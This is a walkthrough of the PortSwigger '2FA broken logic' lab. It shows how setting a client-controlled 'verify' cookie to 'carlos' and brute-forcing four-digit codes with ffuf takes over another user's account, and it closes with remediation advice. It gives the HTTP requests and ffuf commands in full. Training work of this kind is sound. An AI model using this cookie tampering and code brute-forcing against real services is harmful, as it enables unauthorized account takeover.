# PortSwigger Lab: 2FA Broken Logic

| Field                | Details                                                                 |
| -------------------- | ----------------------------------------------------------------------- |
| **Category**         | Authentication                                                          |
| **Difficulty**       | Practitioner                                                            |
| **Tools**            | Burp Suite (Proxy, Repeater), ffuf                                      |
| **Objective**        | Access Carlos's account page by bypassing his two-factor authentication |
| **Test Credentials** | `wiener:peter`                                                          |
| **Victim Username**  | `carlos`                                                                |

---

## Overview

The lab's two-factor authentication (2FA) process trusts a client-controlled `verify` cookie to decide which account is being verified. After the first login step, the server generates a 4-digit code for the user named in `verify`, then sends that code to the email address for that account. Because the cookie is not tied to the session, an attacker can set `verify=carlos` and brute-force Carlos's code without knowing his password.

The attack has four steps:

1. **Understand the flow:** Confirm that `verify` selects the account being verified on `/login2`.
2. **Trigger a code for Carlos:** Request `GET /login2?verify=carlos` so the server generates a code for him.
3. **Brute-force the code:** Use ffuf to test every 4-digit code against `POST /login2` with `verify=carlos`.
4. **Access the account:** Load the `302` response to reach Carlos's account page.

> **Screenshot 1:** Burp Proxy showing the `POST /login2` request with the `verify` cookie
> ![](screenshots/Pasted%20image%2020261208235343.png)

---

## Step 1: Investigate the 2FA Process

1. With Burp running, log in as `wiener:peter`.
2. On the verification page, observe that the server asks for a 4-digit code sent by email.
3. In **Proxy > HTTP history**, inspect the `GET /login2` and `POST /login2` requests. The `verify=wiener` cookie identifies whose code is being checked.

> **Screenshot 2:** `GET /login2` request showing the `verify=wiener` cookie
>
> ![](screenshots/Pasted%20image%2020261208235550.png)

4. Log out.

---

## Step 2: Generate a Code for Carlos

1. Send the `GET /login2` request to **Repeater**.
2. Change the cookie to `verify=carlos` and send the request. The server generates a 2FA code for Carlos and emails it to him.

```http
GET /login2 HTTP/1.1
Host: <lab-id>.web-security-academy.net
Cookie: verify=carlos
```

> **Screenshot 3:** Repeater response after requesting a code for `carlos`
> ![](screenshots/Pasted%20image%2020261208235651.png)

---

## Step 3: Start a Login as wiener and Submit a Wrong Code

1. Go to the login page and sign in as `wiener:peter`.
2. On the verification page, submit an invalid code, such as `0000`.
3. Copy the `session` cookie from this request. The `POST /login2` request needs this session to stay in the pending 2FA state.

> **Screenshot 4:** Browser or Burp showing the invalid code submission and the `session` cookie
> ![](screenshots/Pasted%20image%2020261208235929.png)

---

## Step 4: Brute-Force Carlos's Code with ffuf

1. Generate a wordlist of all 4-digit codes, keeping the leading zeros:

```bash
seq -w 0000 9999 > otps.txt
```

2. Run ffuf against `/login2`, setting `verify=carlos` and the session cookie from Step 3. Match only the `302` response, which indicates a successful verification:

```bash
ffuf -u https://<lab-id>.web-security-academy.net/login2 \
  -X POST \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -H "Cookie: verify=carlos; session=<session-cookie>" \
  -d "mfa-code=FUZZ" \
  -w otps.txt \
  -mc 302 \
  -t 50 \
  -s
```

| Flag | Purpose |
|---|---|
| `-d "mfa-code=FUZZ"` | Places each candidate code in the `mfa-code` parameter |
| `-w otps.txt` | Uses the list of all 10,000 four-digit codes |
| `-mc 302` | Shows only redirects, which indicate a successful code |
| `-t 50` | Runs 50 concurrent requests to speed up the attack |
| `-s` | Suppresses the banner and progress output |

> **Screenshot 5:** ffuf output showing the single `302` response
> ![](screenshots/Pasted%20image%2020261209000741.png)

3. Note the matching code. Only one request should return a `302`.

**Identified verification code for `carlos`:** `0221`

> **Note:** If every request returns a redirect to the login page, the session has probably expired. Log in as `wiener` again, get a fresh `session` cookie, and rerun the command with a lower concurrency value, such as `-t 5`.

---

## Step 5: Access Carlos's Account

1. Load the `302` response in the browser, or submit the identified code on the verification page while `verify` is set to `carlos`.
2. Click **My account** to complete the lab.

> **Screenshot 6:**  
> ![](screenshots/Pasted%20image%2020261209000823.png)

> **Screenshot 7:** Carlos's account page & Lab solved banner
> ![](screenshots/Pasted%20image%2020261209001029.png)

---

## Key Takeaways

- Two-factor authentication must bind the verification step to the server-side session, not to a value the client can change.
- A `verify` cookie or parameter that names the account being verified allows an attacker to choose the victim.
- A 4-digit code has only 10,000 possibilities. Without rate limiting or attempt lockout, it can be brute-forced in seconds.
- Hiding the victim's password is not enough. Protecting the second factor requires the same care as the first.

---

## Remediation

- Store the pending user identity in the server-side session when the first factor succeeds, and ignore any client-supplied account identifier at the verification step.
- Invalidate the pending login after a small number of wrong codes, and rate limit the verification endpoint.
- Use codes with enough entropy and a short expiry, and invalidate them after a single use.
- Regenerate the session after successful authentication.

---

## References

- [PortSwigger: 2FA broken logic](https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-broken-logic)
- [PortSwigger: Multi-factor authentication](https://portswigger.net/web-security/authentication/multi-factor)
- [OWASP: Multifactor Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Multifactor_Authentication_Cheat_Sheet.html)